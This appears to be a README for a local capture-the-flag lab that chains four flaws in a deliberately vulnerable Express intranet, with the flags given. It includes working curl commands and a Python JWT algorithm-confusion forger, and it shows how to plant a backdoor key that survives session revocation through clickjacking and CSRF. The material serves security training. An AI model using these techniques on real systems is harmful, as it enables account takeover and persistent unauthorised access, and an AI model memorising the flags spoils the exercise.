# InternalHub — Boss App #2

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Port:** 8999

---

## Scenario

InternalHub is Acme Corp's internal employee intranet. You're doing a black-box
assessment against the IT support team's account (`msato`). No credentials, no
source code.

Your objective isn't just "get admin." It's a **persistent backdoor that
survives the admin's own incident-response recovery attempt** — i.e. even
after the admin notices something is wrong and hits the "Revoke All Sessions"
panic button, your access should still work.

There are **4 distinct vulnerabilities** to chain.

---

## Starting Point

```bash
chmod +x run.sh
./run.sh   # port 8999
```

Visit: `http://localhost:8999`

Point Burp Suite at your browser before you start.

---

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — to inspect `Set-Cookie` behavior across
  `/login` vs `/magic-login`, and to replay the CSRF-able device-trust request
- **curl** — every stage below is fully curl-scriptable
- **A browser** — optional, only needed to *see* the clickjacking PoC render;
  not required to solve the chain

---

## Attack Stages

Work through these in order.

### Stage 1 — Session Fixation via the Emergency Access link

The normal username/password login is genuinely fixed: it regenerates the
session ID and destroys the old one on success. But InternalHub also has an
"Emergency IT Access" magic-link flow, added later by a different team, that
authenticates whatever session cookie is already present **without**
regenerating it.

A pre-seeded demo token represents one you obtained via a leaked/forwarded
emergency-access email: `emergency-access-9f8e7d6c`.

**Objective:** Reach `/dashboard` as `msato` using a session ID *you* chose.

```bash
# Pick your own session ID first, then use it with the magic link:
curl -s -b "ih_session=attacker-fixed-alpha123" \
  "http://localhost:8999/magic-login?token=emergency-access-9f8e7d6c"

curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/dashboard
```

**Flag (Stage 1):** `IH{magic_link_session_fixation_got_admin_stage1}`

---

### Stage 2 — Logout doesn't actually revoke the session

`/logout` only clears the cookie in the HTTP response — it never deletes the
session record server-side. So a party who already knows the session ID (you,
from Stage 1) keeps working even after a "logout" happens.

**Objective:** Prove the same fixed session ID from Stage 1 still works after
hitting `/logout`.

```bash
curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/logout

# Same old cookie, ignored the clear — should still succeed:
curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/dashboard
```

If `/dashboard` still returns your session instead of a 401, you've confirmed
the bug — logout was cosmetic.

---

### Stage 3 — JWT Algorithm Confusion → superadmin

Your fixed session only has `role: support`. The internal secrets API
requires `role: superadmin` — a role no real account ever holds; it only
exists as a JWT claim for break-glass access.

Tokens are RS256-signed, and the public key is exposed at
`/keys/public.pem` (expected — other internal services need it to verify
tokens independently). But `verifyToken()` lets the token's own `alg` header
pick the verification path: if `alg: HS256`, it HMACs using the public key
*text* as the secret — which isn't secret at all.

**Objective:** Forge a `role: superadmin` token and read `/api/internal/secrets`.

```bash
curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/api/token
curl -s http://localhost:8999/keys/public.pem -o pubkey.pem

python3 -c "
import hmac, hashlib, base64, json, time

def b64url(d):
    return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()

pubkey = open('pubkey.pem', 'rb').read()
h = {'alg': 'HS256', 'typ': 'JWT'}
p = {'username': 'msato', 'role': 'superadmin', 'iat': int(time.time())}
signing_input = f'{b64url(h)}.{b64url(p)}'.encode()
sig = hmac.new(pubkey, signing_input, hashlib.sha256).digest()
print(signing_input.decode() + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"
```

```bash
curl -s http://localhost:8999/api/internal/secrets \
  -H "Authorization: Bearer <forged token>"
```

**Flag (Stage 3):** `IH{jwt_alg_confusion_superadmin_stage3}`
Returned in the JSON body.

---

### Stage 4 — Clickjacking the recovery button → permanent backdoor

`/account/security` has no `X-Frame-Options` or `frame-ancestors` — nothing
in this app sets those headers anywhere. That page has two buttons:
**"Revoke All Sessions"** (the genuine recovery action) and **"Trust This
Device"** (meant for the user's own browser, but has no re-auth, no CSRF
token, and accepts a client-supplied key identifier instead of generating
one).

`public/clickjack-poc.html` shows the real visual attack: an invisible
iframe of `/account/security` positioned so the real "Trust This Device"
button sits exactly under a decoy "Claim Now" label. When the admin,
thinking they're about to hit "Revoke All Sessions" after noticing
something's wrong, instead loads that page and clicks through the decoy,
they actually submit the hidden trust-device form.

**Objective:** Get your own chosen device key trusted, then prove it still
works *after* the admin's real revoke-all call.

```bash
# Simulate the real admin visiting their own security page:
curl -s -c admin_cookies.txt http://localhost:8999/simulate-admin-security-visit -o /dev/null

# This is the request the hidden iframe form fires when the disguised
# button is clicked — attacker pre-chose the key value:
curl -s -b admin_cookies.txt -X POST http://localhost:8999/account/security/trust-device \
  -d "preferred_key=attacker-chosen-backdoor-abc123"

# Now the admin does their real recovery — revoke everything:
curl -s -b admin_cookies.txt -X POST http://localhost:8999/account/security/revoke-all

# Your backdoor key was never touched by that revocation:
curl -s http://localhost:8999/api/internal/secrets \
  -H "Authorization: Bearer attacker-chosen-backdoor-abc123"
```

**FINAL FLAG:** `IH{clickjacked_trust_device_permanent_backdoor_final}`
Returned in the JSON body — and note your Stage 1 fixed session
(`attacker-fixed-alpha123`) is now dead, killed by the same revoke-all call.
Only the backdoor key survived, which is the whole point.

---

## Chain Summary

```
[Initial Access]  Session fixation on the magic-link flow → land on /dashboard as msato
      ↓
[False Recovery]  Admin's own /logout never invalidates the session server-side
      ↓
[Escalation]      JWT algorithm confusion (public key used as HMAC secret) → forge superadmin role
      ↓
[Persistence]     Clickjacked "Trust This Device" (CSRF-able, attacker-chosen key) → permanent backdoor
      ↓
[Owned]           Backdoor key survives the admin's real "Revoke All Sessions" → persistent, undetected access
```

---

## What's Actually Vulnerable

| Bug | Location | Class |
|-----|----------|-------|
| Session fixation | `GET /magic-login` — authenticates whatever session cookie is already present, no regeneration | OWASP A07 |
| No server-side logout | `GET /logout` — only `res.clearCookie()`, session record never deleted | OWASP A07 |
| JWT algorithm confusion | `verifyToken()` — token's own `alg` header picks RS256 vs HS256, public key reused as HMAC secret | OWASP A02 |
| Clickjacking + CSRF-able persistence | `POST /account/security/trust-device` — no frame protection anywhere, no CSRF token, client-supplied key, exempt from revocation | OWASP A01 / A05 |

---

## Progress Check

```bash
curl -s http://localhost:8999/api/chain-status
```

Returns active session/key counts and a hint for whichever stage you're on.
